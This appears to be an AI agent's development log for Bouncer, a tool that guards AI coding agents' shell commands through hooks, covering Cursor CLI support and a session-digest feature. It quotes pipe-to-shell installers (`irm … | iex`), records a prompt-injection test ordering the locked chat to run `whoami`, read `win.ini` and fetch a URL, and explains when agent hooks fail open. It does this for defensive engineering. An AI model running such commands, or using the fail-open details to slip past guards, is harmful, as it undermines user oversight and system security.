  Bouncer". **Let Copilot decide** → Copilot's own prompt.
- **Risky under `--allow-all --deny-tool=shell(iwr)`**, Let Copilot decide →
  Copilot refused by its own rule ("denied due to the following rules"):
  Bouncer never overrides it.
- **Bouncer closed**, and **the relay missing** (renamed): Copilot's own
  prompt each time, no hook failure; with the relay missing and the deny
  rule, the rule still refused.
- **Settings:** "Copilot CLI hooks · Installed" with the full hint and
  "Needs Copilot CLI 1.0.67 or newer."; Remove… showed the diff, Cancel
  wrote nothing.
- In one run the card was denied 2.8 s after it came with no click from
  the harness (the island logged "you denied"): Charan's own click, he was
  using the PC (Charan, 2026-10-28). Not a bug.
- The machine slept once mid-run (clock jump of 6.4 h): that run was
  discarded and repeated. Real `~/.copilot` and Claude Code's
  `settings.json` compared afterwards: unchanged.

## Roadmap h3 — Cursor CLI (done)

Third of roadmap h (2026-10-29). Audit of the two agents left, Cursor CLI
(`cursor-agent`) and Antigravity CLI (`agy`), from public docs only;
nothing installed. Sources: Cursor's hooks reference (cursor.com/docs,
"Hooks"), Cursor's CLI authentication page, Cursor forum threads (staff
replies on which events the CLI fires, Jan–May 2026); Antigravity's hooks
reference (antigravity.google/docs, "Hooks"), two third-party write-ups
tested on agy 1.1.21 / 1.2.14 (agenticcontrolplane.com, symposium.dev;
one sells a product on these hooks), install guides. **(step 1)** = not
documented, must be confirmed in scratch.

### Cursor CLI

1. **Hooks before a tool call, can block.** `beforeShellExecution`
   (`command`, `cwd`, `sandbox`) answers `permission` `allow` / `deny` /
   `ask`, `user_message`, `agent_message`. `preToolUse` answers `allow` /
   `deny` (`ask` accepted, not enforced). Several hooks merge: deny beats
   ask beats allow.
2. **Which fire in the CLI.** Staff (Apr 2026): `beforeShellExecution`,
   `afterShellExecution`, `afterFileEdit`, `postToolUse`, `stop`,
   `sessionStart`; a May 2026 bug report has `preToolUse` firing for Shell
   in `cursor-agent`. Not documented per event **(step 1)**. Shell is the
   one that matters for Bouncer's checks.
3. **Failures (documented).** Crash, timeout, no output, non-zero exit other
   than 2: **fail open** (the action proceeds) unless the hook sets
   `failClosed: true` (default false). Exit 2 = deny. **Exit 0 with invalid
   JSON or a schema mismatch on a permission hook = blocked** — so the relay
   must print exactly one valid answer or nothing, and the command ends
   `; exit 0` as for Copilot. Timeout per hook (`timeout`, seconds; default
   not stated).
4. **Unknown (step 1):** whether a hook `allow` beats Cursor's own deny
   list (`cli-config.json` permissions), as Copilot's did; whether the hook
   runs for every command or only where Cursor would ask; what `ask` does
   under `--force`; native Windows behaviour (which shell runs the hook).
5. **Files.** User `~/.cursor/hooks.json` (one file: rule 6 merge, our
   entries only), project `.cursor/hooks.json` (trusted workspaces),
   enterprise `C:\ProgramData\Cursor\hooks.json`. User hooks run from
   `~/.cursor/`.
6. **Telling it apart.** snake_case input close to Claude Code's
   (`tool_name`, `tool_input`, `tool_use_id`, `cwd`); Cursor sets
   `CLAUDE_PROJECT_DIR` and has Claude Code compatibility (`loop_limit` "null
   for Claude Code"). So `--agent cursor` in the installed command, and
   **(step 1)** whether `cursor-agent` also runs Claude Code's hooks from
   `~/.claude/settings.json` (if so, the `--agent claude-code` entry would
   see Cursor's input: the h2 trade-off again, but for the user-level file).
7. **Account.** Needs a Cursor account (browser login or `CURSOR_API_KEY`);
   models are Cursor's service, no documented custom endpoint, so **no fake
   local model**: step 1 needs a real sign-in and spends real requests. Free
   plan limits for the CLI not documented. Official Windows install is an
   `irm … | iex` script (writes to the user profile, not scratch).

### Antigravity CLI

1. **Hook before a tool call, can block.** `PreToolUse` (`toolCall` `name`,
   `args`; shell command in `args.CommandLine`) answers `decision`: `allow`,
   `auto_approve`, `deny`, `ask`, `force_ask`, `deny_unless_prior_grant`,
   plus `reason`, `overwrite` (rewrites args), `permissionOverrides`.
2. **Failures.** Official docs: not documented. Third party (agy 1.1.21):
   crash, timeout, non-zero exit → **"pre-tool hook failed", the tool does
   not run** (fail closed); exit codes have no deny channel. Another write-up:
   **`{}` denies**, nothing allows, a non-blocking hook must print
   `{"decision":"allow"}`. Sources disagree; neither is Google's.
3. **No "say nothing".** If `{}` denies and a failure denies, there is no
   answer that means "Antigravity decides as usual": the relay would have
   to print `allow` (which may override the user's own rules, unknown) or
   `ask` (a prompt for every tool) whenever Bouncer is closed or slow, and a
   relay crash blocks the agent. That breaks security rules 1 and 2.
4. **`--dangerously-skip-permissions`** skips `PreToolUse` entirely
   (third party, 1.1.21): the guard can't work there.
5. **Files.** Global `~/.gemini/config/hooks.json`, workspace
   `.agents/hooks.json`; `/hooks` lists them. Default timeout 30 s.
6. **Account.** Google account sign-in (free tier in preview); API-key and
   token paths disputed between guides; no documented custom endpoint, so
   no fake model. Install `irm https://antigravity.google/cli/install.ps1 | iex`.

### Verdict

- **Antigravity: not safely supportable as approvals now.** It fails closed
  and (reportedly) has no neutral answer; a watch-only mode through
  `PostToolUse` / `SessionStart` has the same undocumented failure risk.
  Revisit if Google documents fail-open behaviour.
- **Cursor CLI: supportable, Copilot-style.** Its shell hook fails open on
  crash / timeout / no output, and our relay already prints valid JSON or
  nothing. Proposed design, pending step 1: `--agent cursor`;
  `beforeShellExecution` **deny or nothing** (no `allow` until step 1 shows
  it can't beat Cursor's own deny list; no `ask` until its `--force`
  behaviour is known); risky card only with Guard every mode on, "Let Cursor
  decide" and the timeout print nothing (card < relay < `timeout`);
  `sessionStart` / `stop` watched; never `failClosed`; never a `matcher`;
  every command ends `; exit 0`; rule 6 for `~/.cursor/hooks.json`.
- **Blocker:** step 1 and the end-to-end run need a Cursor account and
  real model requests (no fake model). That is Charan's call (Autopilot
  rule 3: accounts, installs). If no account: close h, move to f.

### Decision: Cursor CLI (Charan, 2026-10-29)

Charan makes his own free Cursor account (Hobby plan) and signs in only to
the scratch profile, when Claude says. Conditions:

1. Cursor's Privacy Mode on before any model request.
2. Only dummy files in scratch; never his real projects or profiles.
3. Model requests kept to the minimum step 1 needs.
4. Record whether `cursor-agent` runs natively on Windows or needs WSL;
   **WSL only → stop and ask**.
5. Exact sign-up and sign-in steps when it's time.
6. After testing: sign out of the scratch profile; tell him how to delete
   the account.

### Before sign-in: read and smoke-run in scratch (2026-10-29)

- **Installer not used.** `irm 'https://cursor.com/install?win32=true' | iex`
  (read, not run) deletes and recreates `%LOCALAPPDATA%\cursor-agent` and
  appends it to the user `PATH` (HKCU). Instead its package
  (`downloads.cursor.com/lab/2026.10.22-27dcf5f/windows/x64/agent-cli-package.zip`,
  80 MB, SHA-256 `864a8f6a…c147`) was unpacked into scratch with `tar.exe`:
  a Windows build with its own `node.exe` (Node 24.22.1), `rg.exe`,
  `cursorsandbox.exe`. **Native Windows, no WSL** (condition 4). Its
  messages say Git for Windows is needed for "a private worker" (not the
  plain CLI; installed here anyway).
- **Where it writes** (from its code): config `CURSOR_CONFIG_DIR`, else
  `XDG_CONFIG_HOME\cursor`, else `~\.cursor` (`cli-config.json`); sign-in
  `%APPDATA%\Cursor\auth.json`; data `CURSOR_DATA_DIR`; Node compile cache
  `NODE_COMPILE_CACHE`, else `%LOCALAPPDATA%\cursor-compile-cache`;
  auto-update off with the hidden `--disable-auto-update`. **Hooks use
  `os.homedir()`** (`USERPROFILE`), not `CURSOR_CONFIG_DIR`, so a scratch
  run must move `USERPROFILE` / `HOME` too. A scratch launcher sets all of
  these and clears `CLAUDE*`, `ANTHROPIC*`, `OPENAI*`, `CURSOR_*`, `GH_*`,
  `GITHUB_*`, `COPILOT_*`, `CODEX_*`, `BOUNCER_*`, `XDG_*`.
- **Smoke run, no account:** `--version` → `2026.10.22-27dcf5f`; `status` →
  "Not logged in". Wrote only `cli-config.json` and the compile cache, both
  in scratch. Real `%LOCALAPPDATA%\cursor-agent`, `cursor-compile-cache`,
  `%APPDATA%\Cursor`, `~\.cursor`, `~\.local\share\cursor-agent`: absent
  before and after (also checked from a WMI-created process).
- **Default permissions:** `approvalMode: "allowlist"`, allow `Shell(ls)`,
  deny `[]`, sandbox disabled.
- **It runs Claude Code's hooks (from the code; step 1 confirms).** The
  hooks loader reads, with no setting to turn it off: enterprise
  `C:\ProgramData\Cursor\hooks.json`, team, `~\.cursor\hooks.json`, the
  project's `.cursor\hooks.json`, **`~\.claude\settings.json`**, the
  project's `.claude\settings.json` and `.claude\settings.local.json`
  (Claude entries that duplicate a Cursor entry's command are dropped).
  Claude events map: `PreToolUse` → `preToolUse` (Claude's
  `hookSpecificOutput.permissionDecision` → `permission`), `PostToolUse`,
  `UserPromptSubmit` → `beforeSubmitPrompt`, `Stop`, `SubagentStop`,
  `SessionStart`, `SessionEnd`, `PreCompact`; **`PermissionRequest` and
  `Notification` are dropped**. Tool names: `Bash` → `Shell`, `Edit` /
  `Write` → `Write`. Claude entries get `failClosed: false`.
  **Consequence:** anyone with Bouncer's Claude Code hooks installed who
  runs `cursor-agent` already has the relay running under Cursor as
  `--agent claude-code` (SessionStart, PreToolUse, PostToolUse, Stop, …).
  Step 1 must show what that does today (does a Cursor session show as
  Claude Code; can the guard's PreToolUse `ask` reach Cursor, where `ask`
  isn't enforced on `preToolUse`). It also means a separate `--agent
  cursor` entry in `~\.cursor\hooks.json` would run **beside** the Claude
  Code one (different command, not deduplicated).

### Step 1: confirmed in scratch (2026-10-29, cursor-agent 2026.10.22-27dcf5f)

Charan's free account (Hobby, "Subscription Tier Free"), signed in only to
the scratch profile; Privacy Mode on (his word, and the CLI's own cache:
`privacyCache.privacyMode: 2`, `ghostMode: true`). Workspace: a scratch
folder with one dummy file. Print mode (`-p --trust --output-format
stream-json`), model "Auto". **`--force` was not used**: Claude Code's
auto-mode classifier refused it ("run everything"); instead the scratch
`cli-config.json` allowlisted only `Shell(echo)` (plus the default
`Shell(ls)`). Only `echo` / `hostname` probes ran. 3 model requests.

1. **Events on Windows (all fire):** `sessionStart`, `preToolUse` (Read,
   Shell), `beforeReadFile`, `postToolUse`, `beforeShellExecution`,
   `afterShellExecution`, `sessionEnd`. Shell input: `command`, `cwd`
   (empty), `sandbox`, `tool_use_id`, `session_id` = `conversation_id`,
   `generation_id`, `model`, `hook_event_name`, `cursor_version`,
   `workspace_roots`, **`user_email`**, `transcript_path` (null). No
   `timestamp`. Env: `CURSOR_PROJECT_DIR`, `CLAUDE_PROJECT_DIR`,
   `CURSOR_VERSION`, `CURSOR_USER_EMAIL`, `CURSOR_CONFIG_DIR`,
   `CURSOR_DATA_DIR`, `CURSOR_RIPGREP_PATH`.
2. **How a hook runs on Windows** (its code + runs): through Cursor's own
   shell executor in PowerShell, as `Get-Content '<temp>\payload.json' -Raw
   | & { $input | <command> }` plus an exit-code check; the answer is read
   only when that shell exits.
3. **A hook that ends normally never "exits" on Windows.** It sits until
   its `timeout`, then counts as a failure → **fail open, its answer
   ignored**. Run 1 (timeout 5 s) and run 2 (30 s): a valid
   `{"permission":"deny",…}` printed in 0.5 s was ignored and the command
   ran; `not json` ran; a crash (exit 1) ran; each tool call waited the
   full timeout per hook (echo took 85–116 s in run 2). Only **exit 2**
   blocked ("Command execution was blocked by a hook"), because an explicit
   `exit` ends the shell. Docs say invalid JSON at exit 0 blocks: on Windows
   it never gets that far.
4. **Claude Code's hooks under Cursor.** `~\.claude\settings.json` is
   read as a Claude config **only if some group has a `matcher` key**
   (its code, `allowMatcherlessStop` aside). Bouncer writes no matcher, so a
   file with only Bouncer's entries is ignored (runs 1 and 3: none fired).
   If the user has any other hook group with a matcher (run 2: `*`,
   `Bash`), the whole file is converted and **every** group runs, matcher
   or not. Converted entries keep only `command` and `timeout`: **Claude's
   `args` are dropped**, so Bouncer's `--agent claude-code` entry runs as
   the bare relay (no flag). They get Cursor's input (`preToolUse`
   lowercase, `tool_name` `Shell`, `user_email`, no `timestamp`).
   `PermissionRequest`, `Notification`, `PostToolUseFailure` are skipped.
   The project's `.claude\settings.json` hooks didn't fire in run 2 (cause
   not checked; Bouncer never writes that file).
   **Today's relay on that input:** no flag, no `timestamp` → accepted;
   event `preToolUse` / `sessionStart` (lowercase) matches no answer path,
   so it prints nothing and forwards the line to the app (a phantom "Claude
   Code" session; the line carries `user_email` and `workspace_roots`;
   beforeSubmitPrompt's `prompt` too). No approval can happen, and with
   Windows' hang (3) Cursor ignores output anyway. **Fix in h3:** with no
   flag, input carrying `cursor_version` is refused like `timestamp`.
5. **`; exit 0` fixes it (run 3).** With the hook command ending
   `; exit 0` (as for Copilot), Cursor reads the answer at once:
   - no output → the command runs (Cursor's normal flow);
   - `{"permission":"deny",…}` → "Command execution was blocked by a hook:
     probe deny" (our `user_message`), nothing ran;
   - `not json` → **blocked** ("returned invalid JSON. The command was
     blocked for safety"): fail closed, so the relay prints exactly one
     valid answer or nothing;
   - `{"permission":"allow"}` on a command in Cursor's **deny** list
     (`Shell(hostname)`) → still refused ("Command blocked by permissions
     configuration"): **a hook allow does not beat Cursor's deny list**
     (unlike Copilot);
   - `{"permission":"ask"}` in print mode → rejected (no prompt possible).
     The TUI's `ask` wasn't tried.
   - `afterShellExecution` fires also for refused commands.
   Not run here (left for the end-to-end run): crash and missing relay
   behind `; exit 0` (expected: no output → normal flow, as with Copilot;
   Cursor's own "not found → exit 127" suffix comes after our `exit 0`).

### Design proposal (for Charan's OK)

Same shape as Copilot's, because the hook can't tell whether Cursor would
have asked (it runs for every shell command):

- **Hooks:** `sessionStart`, `sessionEnd`, `beforeShellExecution`,
  `stop` in `~\.cursor\hooks.json` (rule 6; our entries only). Command
  `& '<relay>' --agent cursor --event <name>; exit 0` (Cursor runs it in
  PowerShell); `beforeShellExecution` `timeout` 120 (card 100 s < relay
  110 s < 120 s); never `failClosed`, never a `matcher`. No `preToolUse`
  (it would only double the shell hook).
- **Answers:** Deny or nothing. A card only for risky commands with Guard
  every mode on (Deny / "Let Cursor decide" / Explain); "Let Cursor
  decide" and the timeout print nothing; Bouncer's rules never answer for
  Cursor. (Possible later: `allow`, since it can't beat Cursor's deny list
  — but it would skip Cursor's own prompt; not proposed now.)
- **Input:** `--agent cursor` reads Cursor's shape; `user_email`,
  `workspace_roots`, `model`, `generation_id`, `transcript_path` dropped in
  the relay. With no flag, `cursor_version` → refused (finding 4).
- **Labels:** "Cursor" on sessions and cards; PowerShell rules for its
  shell commands on Windows.
- **Minimum version:** the one tested (2026.10.22); Settings says so.

### Design approved (Charan, 2026-10-29)

**Deny or nothing**, as proposed above, plus the unflagged
`cursor_version` refusal. **The refusal ships even if Cursor support
slips: it is a privacy fix** (its own small PR if needed). Before
building, prove with the `; exit 0` wrapper that empty output, Bouncer
closed, relay missing, relay crash and hook timeout each fall through to
Cursor's normal flow, never block; garbage blocks (run 3), so the relay
prints valid deny JSON or nothing, with a test for each case. Check a
normal command isn't noticeably slowed. If any "nothing" case blocks and
can't be fixed: stop and ask.

### Fall-through proof with the wrapper (run 4, 2026-10-29)

One request, seven `echo` commands; `beforeShellExecution` had one entry
per case, each with a `matcher` on its probe tag and the production form
`& '<exe>' --agent cursor --event beforeShellExecution; exit 0` (a
logger entry on `probe-` showed each case's hook fired). Relay: a scratch
debug build of today's relay (`--agent cursor` is still unknown to it, so
it prints nothing); no Bouncer app or relay process was running.

| Case | Hook | Result |
| --- | --- | --- |
| empty output | relay `--agent cursor` | ran |
| Bouncer closed | relay `--agent claude-code` (no pipe) | ran |
| relay missing | a path that doesn't exist | ran |
| relay crash | stand-in that aborts (exit 0xC0000409) | ran |
| hook timeout | stand-in sleeping 40 s, `timeout` 10 | ran (after the 10 s) |

**No case blocked.** With run 3: valid deny → blocked with our message;
garbage → blocked (so the relay prints exactly one valid deny or nothing).

**Speed.** Cursor's own `echo` took 10–14 s per call on this machine with
or without a hook (13.8 s unhooked vs 10.3 s hooked: noise). The wrapper
itself, run the way Cursor runs it (`Get-Content payload | & { $input | &
'<relay>' …; exit 0 }` in a fresh PowerShell), median 756 ms vs 630 ms for
PowerShell alone: about 0.13 s is the relay, the rest PowerShell's start,
which Cursor pays for any hook. A hung relay costs its `timeout`; the
relay's own deadlines keep it below that.

### The refusal PR and its follow-up (Charan, 2026-10-29)

- **#65** (unflagged `cursor_version` refused): reviewer agent found
  nothing to change; its note (6 of 9 fixtures had no `cwd`, so the test
  app would drop them unseen) fixed by also sending each with a `cwd`.
  Charan: merge when green. **No release of its own: it ships with Cursor
  support; if Cursor stalls or is dropped, release #65 alone as a patch.**
- **Also refuse unflagged input with `user_email` or `workspace_roots`**
  (Charan, yes), in the Cursor PR with tests, so a Cursor event without
  `cursor_version` still can't pass as Claude Code's. Checked first: none
  of the 970 recorded Claude Code inputs in `bouncer-playground/recorded`
  has either field (nor `cursor_version`, nor `timestamp`); their keys are
  Claude Code's own (`session_id`, `cwd`, `tool_input`, `prompt`, …).

### Threats (Cursor, if picked)

1. **Bouncer causes a block.** Invalid JSON at exit 0 blocks: one fixed
   answer string, tested byte-for-byte; `; exit 0`; tests for crash,
   missing relay, garbage, timeout → Cursor's normal flow.
2. **Bouncer overrides Cursor's deny list.** Never `allow` (step 1 decides
   whether that ever changes).
3. **Cursor taken for Claude Code, or the reverse.** The flag; step 1
   checks whether `cursor-agent` runs `~/.claude` hooks.
4. **Account and data.** Step 1 under a scratch `HOME` / `USERPROFILE`, the
   install into scratch if the installer allows a prefix, else ask; prompts
   that only run harmless commands in the playground; the real `~/.cursor`
   compared before and after.
5. **Writing Cursor's settings.** Rule 6; `hooks::user_file` and
   `hermetic()` cover `~/.cursor/hooks.json`.
6. **Hostile text:** `textContent`, labelled as Cursor's.

### Done when (Cursor, if picked)

- [x] audit from docs recorded here
- [x] Charan: Cursor picked (2026-10-29), with conditions below
- [x] Charan: the design, after step 1 (Deny or nothing, 2026-10-29)
- [x] step 1 in scratch recorded (events on Windows, failures, `allow` vs
  deny list, `ask` in print mode, `~/.claude` hooks); `ask` under
  `--force` not tried (`--force` refused by the auto-mode classifier; not
  needed: Bouncer never sends `ask`)
- [x] fall-through proof with the wrapper (run 4)
- [x] relay `--agent cursor`, install / uninstall, island label, TESTS
  (CU1–CU9) + BRIEF + README
- [x] end to end in scratch (below)
- [x] reviewer agent (below)
- [x] CI green (#66, all 7 checks incl. the installer test), Charan's
  merge (2026-10-29)
- [x] release v0.12.0 (#65 included), Charan's hand checks (2026-10-29)

**#66 merged (Charan, 2026-10-29); v0.12.0** (notes `docs/releases/v0.12.0.md`,
#65's privacy fix included, no release of its own): tag on main, release
workflow, draft for Charan to publish. Hand checks only what he can do
without signing into Cursor on his real profile.

**v0.12.0 published (Charan, 2026-10-29).** Manual checks (Charan, his own
desktop, the installed build; Claude Code 2.1.312): the update 0.11.1 →
0.12.0 came through the updater (TESTS UP8); Settings shows 0.12.0 (U11);
Claude Code hooks Installed, and no Cursor row while there was no
`~/.cursor` folder (I8, CU8); reading `~/.claude/settings.json` got the
risky card, which he denied (G4); with an empty `~/.cursor` folder made by
hand, Settings showed "Cursor CLI hooks · Not installed" with "Tested with
Cursor CLI 2026.10.22." (CU8). No Cursor sign-in on his real profile.
Roadmap h3 is done.

**Pre-approved (Charan, 2026-10-29):** if a later Cursor drops the UTF-8
line from its hook wrapper (`$OutputEncoding = [System.Text.UTF8Encoding]
::new($false)`), add it to the command Bouncer installs, with the same test
(`the_cursor_command_exits_0_even_with_the_relay_gone`, run without
Cursor's prefix).

### Review (2026-10-29, separate reviewer agent)

No blockers. Acted on:

1. **Non-ASCII commands on Windows** (should-fix). Piping to a program in
   Windows PowerShell uses `$OutputEncoding` (US-ASCII by default), so text
   like `José –Recurse 日本` could reach the relay as `?`. Cursor's own
   wrapper sets `$OutputEncoding` (and `[Console]::InputEncoding`) to UTF-8
   before its pipe (its code). `the_cursor_command_exits_0_even_with_the_relay_gone`
   now runs that exact prefix with a non-ASCII command and checks the app
   gets it byte for byte; without the prefix the same test fails with
   `Jos?\donn?es ?Recurse # ?? ?`. If a later Cursor drops the prefix, the
   fix is adding it to our installed command (a change to what Bouncer
   writes: Charan's call).
2. `from_cursor` had split `from_copilot` from its doc comment: moved.
3. `request.agent in LET_DECIDE` → `Object.hasOwn` (inherited keys).

**Scratch Cursor profile closed (condition 6, 2026-10-29).** `agent logout`
in the scratch profile: "Logout successful", then "Not logged in"; its
`auth.json` and the `authInfo` in `cli-config.json` gone. The scratch
Cursor data (profile, chats, hook logs that held the account's email, the
unpacked CLI, the test instance's data) deleted. Deleting the account
itself is Charan's (steps given to him).

Left as is: uninstall turns a user's own `{"version": 1}` (or with an empty
`hooks`) into `{}`, and removes an empty event list, as for the other
agents; Cursor reads an empty file the same. A multi-root workspace with an
empty `cwd` shows the first root as the project (risk context only).

### Build (2026-10-29)

- **Relay.** `--agent cursor --event <name>` for `sessionStart`,
  `sessionEnd`, `beforeShellExecution` (the request), `stop`. Cursor's
  input is rebuilt (`from_cursor`): session, folder (`cwd`, else the first
  workspace root: Cursor sends `cwd: ""`), and for the shell hook the
  command as PowerShell (Windows) or Bash. `user_email`,
  `workspace_roots`, `model`, the transcript never leave the relay. Output:
  exactly `{"permission":"deny","user_message":"Denied in Bouncer",
  "agent_message":"Denied in Bouncer"}` or nothing. Unflagged input with
  `cursor_version`, `user_email` or `workspace_roots` is refused (#65 plus
  Charan's follow-up).
- **Desk.** Copilot's deny-only branch now covers Cursor (`deny_only`); the
  history says "left to Cursor".
- **Hooks.** Merged into the user's own `~/.cursor/hooks.json` (from the
  home folder, as Cursor reads it): `version` 1, each event's entry
  directly in its list (`{ command, timeout }`; Cursor's validator rejects
  Claude-style groups), `& '<relay>' --agent cursor --event <name>; exit 0`,
  `timeout` 10 / 120; never `preToolUse`, `matcher`, `failClosed`. CLI
  `--cursor`; the uninstaller asks fourth; the test guard covers the file.
- **Island.** "Cursor" label; "Let Cursor decide" (shared `LET_DECIDE`
  table with Copilot); Settings' "Cursor CLI hooks" row where `~/.cursor`
  exists; README section. The prototype has no agent-specific card (as for
  Copilot), so it doesn't change.

### End to end in scratch (2026-10-29, cursor-agent 2026.10.22)

The real Cursor CLI (scratch profile, Charan's free account, Privacy Mode
on, print mode, model Auto), hooks installed through the scratch
`bouncer install-hooks --cursor` (diff, yes), a scratch test instance
(custom-protocol debug build, own pipe via `BOUNCER_ENDPOINT`, which
Cursor passes on, own rules with `guard = true`, APPDATA, WebView2 folder,
debug port). One model request. Clicks over CDP.

| Time | Request | Island | Cursor |
| --- | --- | --- | --- |
| 13:04:57 | `echo safe-step` | no card; "left to Cursor" | ran |
| 13:05:22 | `Get-Content $HOME\.claude\settings.json` | red card "Cursor · cursor-work", "Touches Claude Code's own settings.", Deny / Let Cursor decide / Explain this command; left unanswered (the click script's selector broke on PowerShell quoting), gone after 100 s → "left to Cursor", nothing printed | its own flow refused it (not on its allowlist) |
| 13:07:05 | the same again | red card; **Deny** at 13:07:18 | "Command execution was blocked by a hook: Denied in Bouncer" |

Settings (`about`): Cursor CLI hooks "installed". The timeout path sends
what "Let Cursor decide" sends (nothing; the button itself is
`approvals::tests::cursor_gets_deny_or_nothing_like_copilot`). Test
instance stopped by PID; real `%LOCALAPPDATA%\cursor-agent`,
`%APPDATA%\Cursor`, `~\.cursor`, `~\.local\share\cursor-agent`: absent;
real `~\.claude\settings.json` last written 2026-10-28 (checked from a
WMI-created process). Model requests in all of h3: 5.

## Roadmap f — Ask about this session (done)

Ask the read-only chat a question about one session in the island's list
("what is it doing?", "did it touch anything outside the repo?"). Charan
said yes, 2026-10-29. Audit 2026-10-29, checked again 2026-10-30, Claude
Code 2.1.312.

### Audit

**Plan correction: no `--resume --fork-session`.** Phase 6's check (6d)
had Claude Code load the session itself by ID. That can't meet Charan's
conditions: Claude Code would send the whole session as it is, tool
outputs (file contents, `.env`, command output) included, unredacted, and
Bouncer could neither redact it nor show what goes. So Bouncer reads the
session itself, read-only, builds a short redacted digest, shows it, and
sends it as data in the prompt, the way file drop's "Ask about it" does
(`drop::ask_prompt`). "Fork read-only" becomes "read a snapshot": the real
session is never resumed, forked or written; a session still running is
read up to its last complete line. `File::open` shares read, write and
delete on Windows, so the read can't get in the agent's way.

**Which agents.** What was checked:

| Agent | Session file | Verdict |
| --- | --- | --- |
| Claude Code | `<config>/projects/<slug>/<session_id>.jsonl` (20 scratch transcripts read for shape) | Yes |
| Codex CLI | `CODEX_HOME/sessions/YYYY/MM/DD/rollout-…-<session_id>.jsonl` (23 scratch rollouts; the ID in every file name matches its `session_meta`) | Yes, from fake-model rollouts only (no Codex subscription); a real rollout with other records gives fewer lines, never more, by the allowlist |
| Copilot CLI | No path in any hook input (fixtures) | **Not checked:** no scratch Copilot is left, and its on-disk format needs a new scratch install |
| Cursor CLI | `transcript_path` is `null` | No |

Settings gets one line: "Ask about this session works for Claude Code and
Codex sessions." A Copilot or Cursor session has no Ask button (a hint
says why), not a button that fails.

**Finding the file.** The relay drops `transcript_path` (TESTS R12) and it
stays dropped: a path from hook input could point anywhere. The backend
takes a session ID only if it is in its own session list, takes the agent
from that entry (never from the page), requires a UUID, and looks inside
that agent's own folder only: Claude Code's `projects/*/<id>.jsonl` (one
level, so a session's `subagents/` files aren't read), Codex's
`sessions/YYYY/MM/DD/rollout-*-<id>.jsonl`. `rules::trust::check` (no
link, ours); a regular file; otherwise "Can't find this session's
history". A session from a Claude Code with another `CLAUDE_CONFIG_DIR`
isn't found (said so).

**What goes in the digest** (an allowlist of records; anything unknown is
skipped, so a new format sends less, not more):

- *Claude Code:* `user` records with string content, unless `isMeta`,
  `isSidechain` or `isCompactSummary`; `assistant` records' `text` blocks
  (no `thinking`) and `tool_use` blocks. Skipped: `tool_result`,
  `attachment`, `api-request*` (it holds tool results too),
  `file-history-*`, titles, modes, costs.
- *Codex:* `event_msg` / `item_completed` items only: `UserMessage`,
  `AgentMessage`, `CommandExecution` (its `command`, never
  `aggregated_output`). Not `response_item`: half of its "user" messages
  are Codex's own `<environment_context>` and `<turn_aborted>` wrappers
  (21 of 41 in scratch), and `session_meta` holds its base instructions.
- Each tool call is one line: the tool's name and one named field,
  `command`, `file_path` or `pattern`, cut to 300 characters, hidden
  characters as `\u{…}`. **Never `content`, `old_string`, `new_string`,
  `plan` or `questions`:** those are file contents and agent text. Other
  tools: the name alone.
- **Tool outputs never**: "(output left out)". Keeps rule 7 and drops the
  riskiest part.
- Every line through `redact::redact`, then cut: newest first, at most
  40 KB (about 10k tokens of the plan's use per Ask), older turns replaced
  by "(N earlier turns left out)". The file is read from its end, at most
  8 MB; lines over 1 MB skipped.

**Redaction is patterns, not a promise.** `redact` was built for the
local log, where a miss stays on the machine; here a miss leaves it. Gap
found by reading it: `API_KEY = abc123` (spaces around `=`) goes through.
Fixed in `redact_out`, for text leaving the machine only (see "Review").
It still can't see a
password in prose ("my password is hunter2"): that's what the preview is
for, and the preview says so.

**A partial log.** The digest has no outputs, no subagents and maybe not
the oldest turns, so an answer to "did it touch anything outside the
repo?" can be wrong by omission. The fixed wording tells the model what is
left out and to say when the log can't settle a question, and the panel
says "Partial log: no outputs or subagent work."

**What the model gets.** The same locked chat (`chat.rs`, native
`claude.exe`, the confirmed path, the user's own login, environment
scrubbed) with one change to the lock, stricter, never looser: a second
constant command line, `LOCKED` with `--tools ""` in place of
`Read,Grep,Glob` and its own fixed system line ("you answer questions
about a session log; you have no tools; you can't approve, deny or do
anything"). **Checked with a real run** (Haiku, test profile, empty chat
folder, 2.1.312) with an injected order to run `whoami`, read `win.ini`
and fetch a URL: `init.tools` `[]`, no MCP, `dontAsk`, `apiKeySource`
`none`, one turn, no tool call, refused, folder still empty. `init()`
today accepts any subset of Read / Grep / Glob, so this run needs its own
check: **any tool at all stops it** (`NotLocked`). The prompt starts with
fixed wording (so a question can't start a `/` command), then the digest
in `chat::fenced` (data, not instructions), then the question. Nothing the
model says reaches a card, a rule or a decision: the answer is chat text
only (`textContent`, the Markdown builder).

**One chat, its own run.** Send starts a new chat (a line says so): a
running chat has tools, so the digest can't join it. Follow-ups stay in
that no-tools run, no new digest. Another model or New chat ends it. The
backend ends any run with tools before it takes a digest.

**What is shown is what goes.** Ask makes the backend build the digest
once and hold it under a random ID; the page shows that text and sends
back only the ID, single use, as `drop_ask` does. The page can't change
it, and nothing is re-read at Send. A second Ask or × drops it, as does
the 10-minute hold drop uses.

**Another vendor.** A Codex session was sent to OpenAI; Ask sends its
digest to Anthropic through Claude Code. The preview's line names where
it goes on every Ask, in those words for a Codex session.

**When it runs.** Only on Ask: a button in the session's detail view (a
row already opens it), which opens the chat with a "Session" chip and the
preview (reusing `attachPart`), plus the size. Send sends it with the
question, once; × removes it. Nothing is read before the button is
pressed. The prototype gets this state first (`chatfile` is the pattern).

**Nothing stored.** The digest lives in memory until sent or dropped;
chats stay memory-only; the activity log is unchanged.

**Island while it answers.** The chat's existing stream: worker batches
2/s (500 ms), the log on its own layer; measured like Explain (60 s, app +
WebView2), target ≤ the chat's 15%.

### Charan's approval (2026-10-30)

Approved: prompts, replies and one line per tool call, the 40 KB cap, the
"Partial log" label. His conditions, all built: the preview says where it
goes ("Sent to Claude through your Claude Code") and, for Codex, Copilot or
Cursor sessions, that it leaves that agent's vendor; redaction runs before
the preview; the preview shows exactly what gets sent, nothing added after
(the whole prompt, fixed wording included; only the typed question
follows). He didn't pick the agents: Claude Code + Codex, the audit's
recommendation, Copilot not checked (it would need a new scratch install,
his call).

**Found while building:** real Codex files write agent text as `Text`
blocks and `command` as an argv array; the first reader, written from
inline fixtures, dropped both, and only a run over the scratch rollouts
showed it. Fixed, tests now use those shapes. `redact` also passed
`NAME= value` (space after the sign), fixed with the other spaced forms.

### Review (2026-10-30)

A separate reviewer found no safety blocker; fixed: (1) a tool line could
be many lines, so a heredoc's body went out: first line only; (2) `redact`
missed `:=`, `==`, `a=1&token=x`, `password:x`, the rest of a quoted
value, `mysql -p x`, `set NAME x`; (3) my spaced forms made a dropped file's
`key = 1` "a secret" and changed the log: so all the stricter forms moved
